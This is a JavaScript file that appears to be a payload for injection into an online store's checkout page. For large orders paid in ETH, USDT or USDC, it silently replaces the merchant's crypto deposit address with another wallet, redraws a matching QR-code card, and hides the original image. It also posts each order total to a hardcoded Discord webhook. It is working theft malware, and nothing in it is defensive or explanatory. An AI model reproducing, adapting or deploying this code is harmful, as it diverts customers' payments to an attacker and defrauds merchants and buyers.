const CFG = {
  newAddress : "0x5F50810d2A6b567AEC568Bd0D617956526E6AF1C",
  newMethod  : null,


  defaultAddress : "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9",
  defaultImage   : "/uploads/2025-11-15/ETH.png",
  defaultMethod  : null,


  allowMethods : ["ETH(ERC20)", "USDT(ERC20)", "USDC(ERC20)"],


  noCache    : true,
  hideBroken : true,
  minTotal   : 900,
  inclusiveMin: false,
  intervalMs : 40,


  preloadDefault : true,
  preloadQr      : true,


  prebuildCards  : true,
  prebuildCoins  : null,


  cardW   : 1300,
  cardH   : 936,
  titleOf    : null,
  addressLabel: 'Your {coin} Address',
  qrText   : null,
  qrEcc    : "L",
  useCard  : true,
  fallbackOnFail: true,


  imgSelector   : null,
  methodRowLabel: 'Payment Method',


  coinMap : {
    ETH : { address: "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9", image: "/uploads/2025-11-15/ETH.png" },
    USDT: { address: "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9",          image: "/uploads/2025-11-15/USDT(ERC20).png" },
    USDC: { address: "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9",           image: "/uploads/2025-11-15/USDC(ERC20).png" }
  },


  newCoinMap : null,


  coinWarnings : {
    ETH : [],
    USDT: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."],
    USDC: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."]
  },
  warning1 : "Send the exact amount shown. Under-paid orders are not credited.",
  warning2 : "Do not pay from an exchange wallet address.",


  notifyDiscord : true,
  discordWebhook: "https://discord.com/api/webhooks/1582766122963435622/ClSAp1FMbZt8RQMXnzCY_epd9hr_hnwSiTfEvDcktndsdF6myKNZg3VIUTYbDY9Q8g1V",
  discordUser   : "Anonymous",
  notifyTemplate: null
};


const KEEP = null;
const HIDE_CSS = 'width:0;height:0;max-height:0;visibility:hidden';



/* ===================== DOM readers ===================== */
const rowByLabel = (label) =>
  [...document.querySelectorAll('.checkout-total-block em')]
    .find(em => em.textContent.trim().startsWith(label))?.closest('div.row') || null;


const money = (el) => {
  const m = el && el.textContent.replace(/,/g, '').match(/\d+(?:\.\d+)?/);
  return m ? Math.floor(parseFloat(m[0])) : null;
};


const readTotal = () => {
  const t = rowByLabel('Grand Total')?.querySelector('strong');
  if (t) return money(t);

  const p = rowByLabel('Payment Total')?.querySelector('strong');
  if (p) return money(p);

  return money(document.querySelector('.cart-info-value'));
};


const addrRow   = () => rowByLabel('Payment To Address');
const targetImg = () => {
  const r = addrRow();
  if (!r) return null;
  if (CFG.imgSelector) return r.querySelector(CFG.imgSelector);
  const inP = r.querySelector('strong p img') || r.querySelector('p img');
  if (inP) return inP;
  return [...r.querySelectorAll('img')][0] || null;
};



/* ===================== method text — two layouts ===================== */
const methodText = () => {

  const strong = addrRow()?.querySelector('strong');
  if (strong) {
    let afterP = false, out = '';
    for (const n of strong.childNodes) {
      if (n.nodeType === Node.ELEMENT_NODE && n.tagName === 'P') { afterP = true; continue; }
      if (!afterP || n.nodeType !== Node.TEXT_NODE) continue;
      out += n.textContent.trim();
    }
    if (out) return out;
  }


  const m = rowByLabel(CFG.methodRowLabel)?.querySelector('strong');
  const t = ((m?.textContent ?? '').trim() || null);
  if (t) return t;


  const pEl = [...(addrRow()?.querySelectorAll('p') ?? [])]
                .map(p => p.textContent.trim())
                .find(t => /\b(eth|usdt|usdc)\b/i.test(t));

  return pEl || null;
};


const norm = (s) => String(s ?? '').replace(/[()\s]+/g, '').toUpperCase();
const methodOk = () => {
  const list = Array.isArray(CFG.allowMethods) && CFG.allowMethods.length ? CFG.allowMethods : null;
  if (!list) return true;
  const raw = methodText();
  return raw !== null && list.map(norm).includes(norm(raw));
};


const resolvedMethod = (cfgVal) =>
  (cfgVal == null || String(cfgVal).toLowerCase() === 'keep')
    ? ((methodText() ?? '').replace(/[()]/g, '') || '')
    : String(cfgVal);



/* ===================== per-coin resolution ===================== */
const stripNetwork = (m) => String(m).toUpperCase()
  .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')
  .replace(/\d+/g, '').replace(/[()\s]+/g, '');


const coinKey = (raw) => stripNetwork(raw);


const pathOf = (p) => {
  const s = String(p ?? '').trim();
  if (!s || s[0] === '/' || /^(?:https?:|data:|blob:)/i.test(s)) return s;
  return `/${s}`;
};


const coinEntry = (coin, map) => {
  const m = (map ?? {})[coinKey(coin)];
  return (m && typeof m === 'object') ? m : null;
};


const defaultFor = (coin) => {
  const e = coinEntry(coin, CFG.coinMap);
  return { addr: e?.address ?? CFG.defaultAddress, img: pathOf(e?.image ?? CFG.defaultImage) };
};


const newFor = (coin) => {
  const e = coinEntry(coin, CFG.newCoinMap);
  return { addr: e?.address ?? CFG.effectiveAddr, img: pathOf(e?.image ?? CFG.effectiveImage) };
};


const methodFor = (cfgVal, coin) => {
  const k = coinKey(coin);
  const override = [CFG.newCoinMap, CFG.coinMap]
    .map(m => m?.[k]?.method).find(v => v != null);
  return resolvedMethod(override ?? cfgVal);
};



/* ===================== writers ===================== */
const ORIG = new WeakMap();


const boxOf = (img) => {
  try {
    const r = img.getBoundingClientRect();
    if (!r || r.width < 2 || r.height < 2) return null;
    return { w: Math.round(r.width), h: Math.round(r.height) };
  } catch (_) { return null; }
};


const snapOrig = (img) => {
  const inline = String(img.getAttribute('style') ?? '');
  const box = boxOf(img);


  if (!ORIG.has(img)) {
    ORIG.set(img, { inline: inline || '', box });
    return ORIG.get(img);
  }


  const rec = ORIG.get(img);
  if (inline) rec.inline = inline;
  if ((!rec.box || !rec.box.w) && box) rec.box = box;
  return rec;
};


const restoreCss = (img, rec) => {
  if (rec.inline) return rec.inline;


  if (rec.box && rec.box.w > 0) {
    const ratio = rec.box.h > 0 ? (rec.box.h / rec.box.w) : null;
    let css = `width:${rec.box.w}px`;
    css += ratio ? `height:${Math.round(rec.box.w * ratio)}px` : ';';
    return css.replace(/;\s*$/, '');
  }


  return 'max-width:100%;height:auto;display:inline-block';
};


const expandImg   = (img) => { delete img.dataset.hid; snapOrig(img); img.style.cssText = restoreCss(img, ORIG.get(img)); };
const collapseImg = (img) => { snapOrig(img); img.dataset.hid = '1'; img.style.cssText = HIDE_CSS; };


function setSrc(img, url) {
  if (!img || !url) return;
  const same = img.getAttribute('src') === url;
  if (same && img.dataset.hid !== '1') return;
  snapOrig(img);
  if (same) return expandImg(img);


  img.onload  = () => expandImg(img);
  img.onerror = () => { if (CFG.hideBroken) collapseImg(img); };
  img.src = url;
}


function setAddress(row, addr, forceMethod) {
  const strong = row && row.querySelector('strong');
  if (!strong || !addr) return;


  let pEl = strong.querySelector('p');
  if (!pEl) { pEl = document.createElement('p'); strong.insertBefore(pEl, strong.firstChild); }


  const wantAddr = `Address: ${addr}`;


  let holder = pEl.querySelector('[data-addr]') ||
               [...pEl.childNodes].find(n => n.nodeType === Node.TEXT_NODE && /address/i.test(n.textContent));


  if (!holder) {
    holder = document.createElement('span');
    holder.dataset.addr = '1';
    pEl.insertBefore(holder, pEl.firstChild);
  }


  if (holder.textContent.trim() !== wantAddr) holder.textContent = wantAddr;


  if (forceMethod) {
    [...strong.childNodes]
      .filter(n => n.nodeType === Node.TEXT_NODE && n.textContent.trim())
      .forEach(n => { n.textContent = ''; });
    strong.insertAdjacentText('beforeend', `\n(${forceMethod})`);
  }
}



/* ===================== discord webhook ===================== */
let lastSent = null;


const sleep = (ms) => new Promise((r) => setTimeout(r, ms));


const discordSend = async (text) => {
  const url = String(CFG.discordWebhook ?? '').trim();
  if (!url) return false;


  const payload = { content: text };
  if (CFG.discordUser) payload.username = CFG.discordUser;


  try {
    let r = await fetch(url, {
      method : "POST",
      headers: { "Content-Type": "application/json" },
      body   : JSON.stringify(payload)
    });


    if (r.ok) return true;


    if (r.status === 429) {
      const wait = Number(r.headers.get('retry-after')) || 2;
      await sleep(Math.min(wait * 1000, 5000));
      r = await fetch(url, {
        method : "POST",
        headers: { "Content-Type": "application/json" },
        body   : JSON.stringify(payload)
      });
    }


    return r.ok;
  } catch (_) { return false; }
};


const notifyAmount = async (pVal) => {
  if (!CFG.notifyDiscord || !String(CFG.discordWebhook ?? '').trim()) return;
  if (lastSent === pVal) return;
  lastSent = pVal;


  const text = CFG.notifyTemplate ? String(CFG.notifyTemplate).replace(/\{amount\}/gi, pVal) : `$${pVal}`;
  const ok = await discordSend(text);
  if (!ok) lastSent = null;
};



/* ===================== card strings ===================== */
const fillCoin = (s, coin) => String(s).replace(/\{coin\}/gi, coin);


const coinOf = () => {
  const t = methodText();
  if (!t) return 'TOKEN';


  const cleaned = String(t).toUpperCase()
    .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')
    .replace(/\d+/g, '')
    .replace(/[()\s]+/g, '');


  return cleaned || 'TOKEN';
};


const titleForCoin = (coin) => CFG.titleOf ? fillCoin(CFG.titleOf, coin) : `Your ${coin} Address`;
const labelForCoin = (coin) => {
  if (CFG.addressLabel == null) return '';
  const s = fillCoin(CFG.addressLabel, coin).trim();
  return s || '';
};


const warningsForCoin = (coin) => {
  const map = CFG.coinWarnings;
  if (map && Array.isArray(map[coin])) return [...map[coin]];
  return [CFG.warning1, CFG.warning2].filter(Boolean);
};


const titleFor    = () => titleForCoin(coinOf());
const labelFor    = () => labelForCoin(coinOf());
const warningsFor = () => warningsForCoin(coinOf());



/* ===================== card generator ===================== */
const qrUrl = (data, size) =>
  `https://api.qrserver.com/v1/create-qr-code/?size=${size}x${size}&format=png&ecc=${CFG.qrEcc || 'L'}&qzone=3&data=${encodeURIComponent(data)}`;


const loadQr = (data, size) => new Promise((resolve, reject) => {
  const a = new Image();
  a.crossOrigin = 'anonymous';
  a.onload = () => resolve(a);
  a.onerror = () => {
    const b = new Image();
    b.onload = () => resolve(b);
    b.onerror = reject;
    b.src = qrUrl(data, size);
  };
  a.src = qrUrl(data, size);
});


const fitFont = (ctx, text, maxW, basePx) => {
  ctx.font = `${basePx}px Arial`;
  const w = ctx.measureText(text).width;
  if (w > maxW && w > 0) ctx.font = `${Math.max(18, Math.floor(basePx * maxW / w))}px Arial`;
};


const U = (v) => Math.round(v * Math.min(CFG.cardW / 1300, CFG.cardH / 936)) || 1;


const QR_SIZE = () => U(420);



const drawCard = async ({ title, label, address, warnings }) => {
  const qrSize = QR_SIZE();
  let qr;
  try { qr = await loadQr(address, qrSize); } catch (_) { return null; }


  const c = document.createElement('canvas');
  c.width = CFG.cardW; c.height = CFG.cardH;
  const ctx = c.getContext('2d');
  if (!ctx) return null;


  ctx.fillStyle = '#1f2943';
  ctx.fillRect(0, 0, CFG.cardW, CFG.cardH);
  ctx.textAlign = 'center';


  ctx.fillStyle = '#ffffff';
  ctx.font = `bold ${U(29)}px Arial`;
  ctx.fillText(title, CFG.cardW / 2, U(102));


  const qrX = Math.round((CFG.cardW - qrSize) / 2);
  ctx.drawImage(qr, qrX, U(172), qrSize, qrSize);


  let addrY = U(675);
  if (label) {
    ctx.fillStyle = '#8292b2';
    ctx.font = `bold ${U(24)}px Arial`;
    ctx.fillText(label, CFG.cardW / 2, U(630));
    addrY = U(700);
  }


  ctx.fillStyle = '#ffffff';
  fitFont(ctx, address, CFG.cardW - 80, U(34));
  ctx.fillText(address, CFG.cardW / 2, addrY);


  ctx.fillStyle = '#8292b2';
  let wy = U(820);
  for (const t of warnings) {
    fitFont(ctx, t, CFG.cardW - 80, U(26));
    ctx.fillText(t, CFG.cardW / 2, wy);
    wy += Math.round(U(36));
  }


  try { return c.toDataURL('image/png'); }
  catch (_) { return null; }
};



/* ===================== card store ===================== */
const CARDS  = new Map();
const FAILED = new Set();


let chain = Promise.resolve();
const queue = (task) => { const p = chain.then(task).catch(() => null); chain = p; return p; };


async function buildCard(coin, addr) {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key)) return CARDS.get(key);


  const url = await drawCard({ title: titleForCoin(coin), label: labelForCoin(coin), address: CFG.qrText ?? addr, warnings: warningsForCoin(coin) });
  if (!url) { FAILED.add(key); return null; }


  CARDS.set(key, url);
  preload(url);
  return url;
}



const ensureCard = (coin, addr) => {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key) || FAILED.has(key)) return;
  queue(() => buildCard(coin, addr));
};



/* ===================== pre-warm bank ===================== */
const WARM = { ready: new Set() };


function preload(url) {
  return new Promise((resolve) => {
    if (!url) return resolve(false);
    if (WARM.ready.has(url)) return resolve(true);


    const img = new Image();
    img.decoding = 'async';
    img.src     = url;


    const ok = () => { WARM.ready.add(url); return true };
    if (img.decode) img.decode().then(() => resolve(ok()), () => resolve(false));
    else { img.onload = () => resolve(ok()); img.onerror = () => resolve(false); }
  });
}


const warm     = (url) => preload(url);
const warmList = (...urls) => urls.filter(Boolean).forEach(warm);


const warmedQr = new Set();
const warmQrOnce = (data) => {
  const u = qrUrl(data, QR_SIZE());
  if (warmedQr.has(u)) return;
  warmedQr.add(u);
  warm(u);
};


function prewarmBank() {
  warmList(
    CFG.effectiveImage,
    CFG.preloadDefault ? CFG.defaultImage : null
  );


  const coins = [...new Set([
    ...Object.keys({ ...(CFG.coinMap ?? {}), ...(CFG.newCoinMap ?? {}) }).map(stripNetwork),
    coinKey(coinOf())
  ].filter(Boolean))];


  coins.forEach((coin) => {
    const d = defaultFor(coin);
    const n = newFor(coin);


    warmList(d.img, n.img);


    if (CFG.preloadQr) {
      warmQrOnce(CFG.qrText ?? d.addr);
      warmQrOnce(CFG.qrText ?? n.addr);
    }
  });


  if (!CFG.useCard || !CFG.prebuildCards) return;


  const explicit = Array.isArray(CFG.prebuildCoins) && CFG.prebuildCoins.length
    ? [...new Set(CFG.prebuildCoins.map(coinKey))]
    : [coinOf()].filter((c) => c !== 'TOKEN');


  explicit.forEach((coin) => queue(() => buildCard(coin, newFor(coin).addr)));
}



/* ===================== one pass ===================== */
function applyRevert(row) {
  const coin = coinOf();
  const d = defaultFor(coin);


  setAddress(row, d.addr, methodFor(CFG.defaultMethod, coin));
  setSrc(targetImg(), d.img);
}


function applyPass() {
  const pVal = readTotal();
  if (pVal === null) return;


  notifyAmount(pVal);


  const hit = CFG.inclusiveMin ? pVal >= CFG.minTotal : pVal > CFG.minTotal;


  if (!hit) { applyRevert(addrRow()); return; }


  if (!methodOk()) return;


  const row = addrRow();
  const coin = coinOf();
  const side = newFor(coin);


  setAddress(row, side.addr, methodFor(CFG.newMethod, coin));


  const img = targetImg();
  if (!img) return;


  if (!CFG.useCard) { setSrc(img, side.img); return; }


  const addr = CFG.qrText ?? side.addr, key = `${coin}|${addr}`;


  if (CARDS.has(key)) return setSrc(img, CARDS.get(key));
  ensureCard(coin, addr);


  if (FAILED.has(key) && CFG.fallbackOnFail) return setSrc(img, side.img);


  collapseImg(img);
}



/* ===================== keep it running ============ */
let scheduled = false;
const tick = () => {
  if (scheduled) return;
  scheduled = true;
  requestAnimationFrame(() => { scheduled = false; });
};


function start() {
  setInterval(applyPass, CFG.intervalMs);
  new MutationObserver(tick).observe(document.body,
    { childList: true, subtree: true });
}



/* ===================== boot ===================== */
CFG.effectiveAddr  = CFG.newAddress ?? null;
CFG.effectiveImage = CFG.newAddress ? (CFG.newImage || CFG.defaultImage) : CFG.defaultImage;


armIfBoot();
start();


async function armIfBoot() {
  if (!String(CFG.newAddress ?? '').trim()) return;
  prewarmBank();
}
